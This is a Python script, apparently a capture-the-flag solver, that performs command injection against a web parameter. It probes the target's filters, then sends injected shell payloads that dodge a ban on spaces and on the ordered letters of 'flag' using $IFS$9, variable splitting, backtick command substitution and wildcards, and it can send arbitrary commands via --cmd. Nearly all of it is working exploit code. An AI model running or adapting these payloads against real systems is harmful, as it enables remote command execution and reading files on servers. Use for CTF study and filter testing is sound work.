#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
web_cmd_bypass.py —— 命令注入里「空格 + 关键字顺序正则」的等价改写

归约
----
过滤词表画的是「提交的字符」的边界：
  - `/ /`（空格）被禁  → 用 shell 自身的分隔符 `$IFS$9` 造空格，不改语义
  - `/.*f.*l.*a.*g.*/` 被禁 → 不是「flag 这个词」被禁，而是**按顺序出现 f,l,a,g**就被禁
    → 把 `g` 放到 `f` 之前即可破坏顺序：`;a=g;cat$IFS$9fla$a.php`
  - 反引号 `` `ls` `` 让文件名由 shell 现场生成，请求串里根本不出现目标名
所以突破口是「换一条等价的写法」，不是找更多 payload。

已验证：先发带空格的探针拿到 `fxck your space!`、再发带 flag 的探针拿到
`fxck your flag!`，把过滤规则**画出来**再构造；不要凭题名套标准答案。

用法
----
  python web_cmd_bypass.py --url http://T/ --param ip --probe
  python web_cmd_bypass.py --url http://T/ --param ip
  python web_cmd_bypass.py --url http://T/ --param ip --cmd 'cat$IFS$9`ls`'
"""
import argparse
import os
import re
import sys
import urllib.parse
import urllib.request

FLAG_RE = re.compile(
    r"(CTF2\{[^}]*\}|DASCTF\{[^}]*\}|flag\{[^}]*\}|FLAG\{[^}]*\})", re.I)
PROBE = "CTFPROBE44"


def req(url, param, value, method, extra, timeout):
    d = dict(extra or {})
    d[param] = value
    body = None
    if method.upper() == "GET":
        full = url + ("&" if "?" in url else "?") + urllib.parse.urlencode(d)
    else:
        full = url
        body = urllib.parse.urlencode(d).encode()
    r = urllib.request.Request(full, data=body, headers={"User-Agent": "ctf-tool/1.0"})
    with urllib.request.urlopen(r, timeout=timeout) as f:
        return f.read().decode("utf-8", "replace")


def flat(t):
    return re.sub(r"\s+", " ", re.sub(r"<[^>]+>", " ", t)).strip()


def hit(t, label=""):
    m = FLAG_RE.search(t)
    if m:
        print("\n=== FLAG ===%s\n%s" % ((" (" + label + ")") if label else "", m.group(1)))
        sys.stdout.flush()
        os._exit(0)


def main():
    a = build_args()
    R = lambda v: req(a.url, a.param, a.prefix + v, a.method, a.extra, a.timeout)

    print("[*] 1) 画过滤规则（每条探针都要能区分一种状态）")
    probes = [
        ("空格", ";echo " + PROBE),
        ("$IFS 造空格", ";echo$IFS$9" + PROBE),
        ("flag 字样", ";cat$IFS$9flag.php"),
        ("列目录", ";ls"),
    ]
    rules = {}
    for name, p in probes:
        t = R(p)
        rules[name] = t
        print("    [%s] %s" % (name, flat(t)[-160:]))
    space_blocked = bool(re.search(r"space|symbol", rules["空格"], re.I))
    ifs_ok = PROBE in rules["$IFS 造空格"]
    flag_blocked = bool(re.search(r"flag|symbol", rules["flag 字样"], re.I))
    print("    判定：空格被禁=%s | $IFS 可用=%s | flag 顺序被禁=%s"
          % (space_blocked, ifs_ok, flag_blocked))
    if a.probe:
        return 0
    hit(rules["列目录"])

    if a.cmd:
        print("[*] 2) --cmd 自定义：%s" % a.cmd)
        t = R(";" + a.cmd)
        print("    %s" % flat(t)[-500:])
        hit(t, "cmd")
        return 1

    print("[*] 2) 等价改写（拆词 / 让 shell 现场生成文件名）")
    cands = [
        ";a=g;cat$IFS$9fla$a.php",          # g 提前，破坏 f.*l.*a.*g
        ";b=ag;cat$IFS$9fl$b.php",          # 同上，拆在 ag
        ";cat$IFS$9`ls`",                   # 反引号列目录，请求串不含 flag
        ";a=g;cat$IFS$9fla$a*",             # 通配（若 * 未被禁）
    ]
    for c in cands:
        t = R(c)
        tail = flat(t)[-400:]
        print("    %-34s -> %s" % (c, tail))
        f = FLAG_RE.search(t)
        if f:
            print("\n=== FLAG === (%s)\n%s" % (c, f.group(1)))
            sys.stdout.flush()
            os._exit(0)
    print("[!] 未命中；用 --probe 看过滤文案，或 --cmd 手工构造")
    return 1


def build_args():
    p = argparse.ArgumentParser(description="命令注入：空格与关键字顺序过滤的等价改写")
    p.add_argument("--url", required=True)
    p.add_argument("--param", default="ip")
    p.add_argument("--prefix", default="127.0.0.1")
    p.add_argument("--extra", nargs="*", default=[])
    p.add_argument("--method", default="GET", choices=["GET", "POST"])
    p.add_argument("--timeout", type=int, default=15)
    p.add_argument("--probe", action="store_true")
    p.add_argument("--cmd", help="自定义命令体（不含前缀与分号）")
    a = p.parse_args()
    a.extra = dict(x.split("=", 1) for x in a.extra if "=" in x)
    return a


if __name__ == "__main__":
    sys.exit(main())
